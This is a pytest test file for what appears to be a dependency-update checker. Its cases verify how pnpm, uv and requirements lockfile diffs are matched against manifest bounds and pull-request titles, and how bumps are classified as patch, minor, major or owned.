BAR = ("-  bar@1.0.0:", "-    resolution: {integrity: sha512-aa}", "+  bar@1.0.1:", "+    resolution: {integrity: sha512-bb}")


@pytest.mark.parametrize("hunk, expected", [
    (pnpm("snapshots:", *BAR), []),
    # without a section, from the hunk's header or its lines, an entry isn't taken as transitive
    (pnpm("", *BAR), ["pnpm-lock.yaml changes packages that aren't bumped: bar"]),
    (pnpm("patchedDependencies:", "+  bar@1.0.0:", "+    path: patches/bar.patch", "+    hash: abc"), ["pnpm-lock.yaml changes packages that aren't bumped: bar"]),
    (pnpm("packages:", " patchedDependencies:", "+  bar@1.0.0:", "+    path: patches/bar.patch"), ["pnpm-lock.yaml changes packages that aren't bumped: bar"]),
])
def test_pnpm_section_from_the_hunk_header(hunk, expected):
    assert bc.lockfile_problems([hunk], ["vue"]) == expected


def foo_manifest(old, new):
    return lock("pyproject.toml", '   dependencies = [', f'-  "foo{old}",', f'+  "foo{new}",')


@pytest.mark.parametrize("files, expected", [
    # a manifest's bound doesn't stand in for the version the lockfile installs
    ([foo_manifest(">=1.2.3", ">=1.2.4"), foo_lock('-version = "1.2.3"', '+version = "2.0.0"')], ["foo: the lockfile's new version isn't the title's 1.2.4"]),
    ([foo_manifest(">=1.2.3", ">=1.2.4"), foo_lock('-version = "1.1.0"', '+version = "1.2.4"')], ["foo: the lockfile's old version isn't the title's 1.2.3"]),
    ([foo_manifest(">=1.2.3", ">=1.2.4"), foo_lock('-version = "1.2.3"', '+version = "1.2.4"')], []),
    # with no lockfile showing the package, the manifest is what ties the bump
    ([foo_manifest("==1.2.3", "==1.2.4")], []),
    ([foo_manifest("==1.2.3", "==1.2.5")], ["foo: the lockfile's new version isn't the title's 1.2.4"]),
    ([foo_manifest("==1.2.3", "==1.2.4"), lock("requirements.txt", "-bar==1", "+bar==2")], ["requirements.txt changes packages that aren't bumped: bar"]),
])
def test_lockfile_versions_outrank_manifest_bounds(files, expected):
    assert bc.problems(pull(FOO), files, GREEN, NOTES) == expected


def test_kinds_grade_each_name_as_problems_does():
    renovate = lock("uv.lock", ' name = "foo"', '-version = "1.2.3"', '+version = "1.2.4"')
    assert bc.kinds(pull("Update dependency foo to v1.2.4"), [renovate]) == {"foo": "patch"}
    assert bc.kinds(pull("Update dependency foo to v1.2.4"), []) == {"foo": None}
    assert bc.kinds(pull("Bump a from 1.0.0 to 1.1.0 and b from 2.0.0 to 3.0.0"), []) == {"a": "minor", "b": "major"}
    assert bc.kinds(pull("⬆️ Update music-assistant-models to 1.1.260"), []) == {"music-assistant-models": "owned"}
    assert bc.kinds(pull("Fix the player"), []) == {}
